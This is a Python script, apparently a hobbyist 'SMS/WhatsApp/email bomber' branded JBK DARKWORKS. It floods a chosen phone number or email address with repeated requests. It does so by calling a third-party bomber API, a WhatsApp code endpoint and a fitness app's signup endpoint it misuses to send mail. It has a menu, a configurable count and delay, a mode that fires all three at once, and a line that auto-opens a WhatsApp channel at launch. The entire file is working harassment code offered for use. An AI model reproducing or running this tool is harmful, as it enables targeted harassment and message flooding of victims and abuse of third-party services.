import os
import asyncio
import aiohttp
import time

# --- API ENDPOINTS ---
SMS_API = "https://shadowscriptz.xyz/shadowapisv4/smsbomberapi.php"
WHATSAPP_API = "https://get-wp-creds-json-and-access-token.onrender.com/code"
EMAIL_API = "https://prod.fitflexapp.com/api/users/signupV1"

def clear():
    os.system('clear' if os.name == 'posix' else 'cls')

async def call_api(session, mode, target):
    """Handles individual API logic based on type"""
    try:
        if mode == "sms":
            # GET Request for ShadowScriptz
            async with session.get(SMS_API, params={"number": target}, timeout=10) as r:
                return r.status == 200
        
        elif mode == "whatsapp":
            # GET Request for WP Creds
            async with session.get(WHATSAPP_API, params={"number": target}, timeout=10) as r:
                return r.status == 200
        
        elif mode == "email":
            # POST Request for FitFlex
            payload = {"type": "email", "user_platform": "Android", "country_id": "162", "email": target}
            async with session.post(EMAIL_API, json=payload, timeout=10) as r:
                return r.status == 200
        return False
    except:
        return False

async def run_bomber(mode):
    # Setup Inputs
    if mode == "email":
        target = input("\n📧 ENTER TARGET EMAIL: ")
    elif mode == "multi":
        target_num = input("\n📱 ENTER TARGET NUMBER (92xxx): ")
        target_email = input("📧 ENTER TARGET EMAIL: ")
    else:
        target = input("\n📱 ENTER TARGET NUMBER (92xxx): ")
    
    count = int(input("🔁 ENTER AMOUNT: "))
    delay = float(input("⏱️ ENTER DELAY (sec): "))

    success, failed = 0, 0

    async with aiohttp.ClientSession() as session:
        for i in range(count):
            if mode == "multi":
                # Run all 3 concurrently
                tasks = [
                    call_api(session, "sms", target_num),
                    call_api(session, "whatsapp", target_num),
                    call_api(session, "email", target_email)
                ]
                results = await asyncio.gather(*tasks)
                success += sum(1 for r in results if r)
                failed += sum(1 for r in results if not r)
            else:
                # Run single mode
                if await call_api(session, mode, target):
                    success += 1
                else:
                    failed += 1

            # Progress Bar
            percent = int((i + 1) / count * 100)
            bar = "█" * (percent // 10) + "░" * (10 - percent // 10)
            print(f"\r📡 [{bar}] {percent}% | ✅ {success} ❌ {failed}", end="")
            await asyncio.sleep(delay)

    print(f"\n\n✨ PROCESS COMPLETED!\nTotal Success: {success}\nTotal Failed: {failed}")

async def main():
    # WhatsApp Channel Auto-Open
    os.system("xdg-open https://whatsapp.com/channel/0029VbB4Y41EVccLcCk8lK1p")
    input("👉 Press Enter to start JBK DARKWORKS tool...")
    
    while True:
        clear()
        print("╔════════════════════════════════════╗")
        print("║        JBK DARKWORKS MULTI BOMBER         ║")
        print("║         DEV |° SHAHZADA FAHAD             ║")
        print("╚════════════════════════════════════╝\n")
        print("1️⃣  SMS BOMBING")
        print("2️⃣  WHATSAPP BOMBING")
        print("3️⃣  EMAIL BOMBING")
        print("4️⃣  🔥 MULTI-BOMB (ALL THREE) 🔥")
        print("0️⃣  EXIT")

        choice = input("\n🎯 SELECT OPTION: ").strip()

        if choice == "1": await run_bomber("sms")
        elif choice == "2": await run_bomber("whatsapp")
        elif choice == "3": await run_bomber("email")
        elif choice == "4": await run_bomber("multi")
        elif choice == "0": break
        else: print("❌ Invalid Choice!"); time.sleep(1)

if __name__ == "__main__":
    try:
        asyncio.run(main())
    except KeyboardInterrupt:
        print("\n🚫 Stopped by user.")
